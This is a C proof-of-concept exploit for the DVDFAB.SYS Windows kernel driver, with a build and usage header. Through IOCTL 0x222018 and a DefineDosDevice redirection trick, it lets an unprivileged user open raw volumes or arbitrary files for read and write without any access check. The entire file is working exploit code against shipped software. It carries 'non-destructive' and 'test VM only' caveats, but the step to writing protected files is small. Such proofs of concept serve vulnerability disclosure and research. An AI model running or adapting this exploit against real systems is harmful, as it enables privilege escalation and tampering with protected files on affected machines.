/*
 * PoC: DVDFAB.SYS (md5 075793e4fd36666a9fabd067f923424e) IOCTL 0x222018
 * Kernel-mode ZwCreateFile proxy without OBJ_FORCE_ACCESS_CHECK / OBJ_KERNEL_HANDLE.
 * The driver opens "\??\<letter>:" with a caller-chosen access mask and returns the
 * (access-check-free) handle to the calling, unprivileged process.
 *
 * Build (Linux host, MinGW-w64):
 *   x86_64-w64-mingw32-gcc -O2 -Wall -o createfile_poc.exe createfile_poc.c
 *
 * Usage (standard user, driver loaded, in a disposable test VM only):
 *   createfile_poc.exe volume [C]
 *       Opens the raw volume \??\C: for read through the driver and prints the boot
 *       sector OEM ID. A direct CreateFile("\\.\C:", GENERIC_READ) is attempted first
 *       to show that the user is normally denied.
 *   createfile_poc.exe file <existing NT path, e.g. \??\C:\Windows\System32\drivers\etc\hosts>
 *       Defines a private drive letter pointing at the file and asks the driver to open
 *       it with GENERIC_READ|GENERIC_WRITE. Reports success; NOTHING is written.
 *
 * Non-destructive: only reads, or opens for write and closes without writing.
 */
#include <windows.h>
#include <stdio.h>
#include <wchar.h>

#define IOCTL_DVDFAB_OPEN 0x222018

#pragma pack(push, 1)
typedef struct {
    DWORD Access;   /* +0x0 DesiredAccess (driver ORs SYNCHRONIZE) */
    DWORD Share;    /* +0x4 ShareAccess */
    BYTE  Letter;   /* +0x8 drive letter -> "\??\<Letter>:" */
    BYTE  Pad[3];
} DVDFAB_OPEN_IN;   /* InputBufferLength must be >= 0xC */
#pragma pack(pop)

static HANDLE driver_open_letter(HANDLE dev, char letter, DWORD access)
{
    DVDFAB_OPEN_IN in = {0};
    ULONGLONG out = 0;   /* OutputBufferLength must be exactly 8 */
    DWORD ret = 0;
    BYTE buf[sizeof(in) > sizeof(out) ? sizeof(in) : sizeof(out)];

    in.Access = access;
    in.Share  = FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE;
    in.Letter = (BYTE)letter;
    memcpy(buf, &in, sizeof(in));

    if (!DeviceIoControl(dev, IOCTL_DVDFAB_OPEN, buf, sizeof(in), &out, sizeof(out), &ret, NULL)) {
        printf("[-] DeviceIoControl failed: %lu\n", GetLastError());
        return INVALID_HANDLE_VALUE;
    }
    return (HANDLE)(ULONG_PTR)out;
}

static int do_volume(HANDLE dev, char letter)
{
    char path[] = "\\\\.\\C:";
    path[4] = letter;
    HANDLE direct = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                                NULL, OPEN_EXISTING, 0, NULL);
    if (direct == INVALID_HANDLE_VALUE)
        printf("[*] Direct open of %s as current user failed (error %lu), as expected.\n", path, GetLastError());
    else {
        printf("[!] Direct open of %s succeeded; current user is already privileged.\n", path);
        CloseHandle(direct);
    }

    HANDLE h = driver_open_letter(dev, letter, GENERIC_READ);
    if (h == INVALID_HANDLE_VALUE || h == NULL) {
        printf("[-] Driver did not return a handle.\n");
        return 1;
    }
    printf("[+] Driver returned volume handle %p\n", h);

    BYTE sector[512];
    DWORD rd = 0;
    if (!ReadFile(h, sector, sizeof(sector), &rd, NULL) || rd != sizeof(sector)) {
        printf("[-] ReadFile on volume failed: %lu\n", GetLastError());
        CloseHandle(h);
        return 1;
    }
    printf("[+] Raw boot sector read as unprivileged user. OEM ID: \"%.8s\", signature %02X%02X\n",
           (char *)sector + 3, sector[511], sector[510]);
    CloseHandle(h);
    return 0;
}

static char free_letter(void)
{
    DWORD used = GetLogicalDrives();
    for (int i = 25; i >= 3; i--)
        if (!(used & (1u << i)))
            return (char)('A' + i);
    return 0;
}

static int do_file(HANDLE dev, const char *ntpath)
{
    char letter = free_letter();
    if (!letter) {
        printf("[-] No free drive letter.\n");
        return 1;
    }
    char dos[3] = { letter, ':', 0 };
    /* Per-logon (LUID) device-map entry; no admin rights required. */
    if (!DefineDosDeviceA(DDD_RAW_TARGET_PATH | DDD_NO_BROADCAST_SYSTEM, dos, ntpath)) {
        printf("[-] DefineDosDevice failed: %lu\n", GetLastError());
        return 1;
    }
    printf("[*] %s -> %s\n", dos, ntpath);

    HANDLE h = driver_open_letter(dev, letter, GENERIC_READ | GENERIC_WRITE);
    DefineDosDeviceA(DDD_RAW_TARGET_PATH | DDD_REMOVE_DEFINITION | DDD_EXACT_MATCH_ON_REMOVE |
                     DDD_NO_BROADCAST_SYSTEM, dos, ntpath);

    if (h == INVALID_HANDLE_VALUE || h == NULL) {
        printf("[-] Driver did not return a handle (open failed in kernel).\n");
        return 1;
    }
    printf("[+] Got READ|WRITE handle %p to %s without any ACL check. Not writing; closing.\n", h, ntpath);
    CloseHandle(h);
    return 0;
}

int main(int argc, char **argv)
{
    if (argc < 2) {
        printf("usage: %s volume [letter] | file <NT path>\n", argv[0]);
        return 1;
    }
    HANDLE dev = CreateFileA("\\\\.\\DVDFab", GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                             NULL, OPEN_EXISTING, 0, NULL);
    if (dev == INVALID_HANDLE_VALUE)   /* FILE_ANY_ACCESS IOCTLs also work with zero access */
        dev = CreateFileA("\\\\.\\DVDFab", 0, FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, OPEN_EXISTING, 0, NULL);
    if (dev == INVALID_HANDLE_VALUE) {
        printf("[-] Cannot open \\\\.\\DVDFab: %lu\n", GetLastError());
        return 1;
    }

    int rc;
    if (!strcmp(argv[1], "volume"))
        rc = do_volume(dev, argc > 2 ? argv[2][0] : 'C');
    else if (!strcmp(argv[1], "file") && argc > 2)
        rc = do_file(dev, argv[2]);
    else {
        printf("bad arguments\n");
        rc = 1;
    }
    CloseHandle(dev);
    return rc;
}
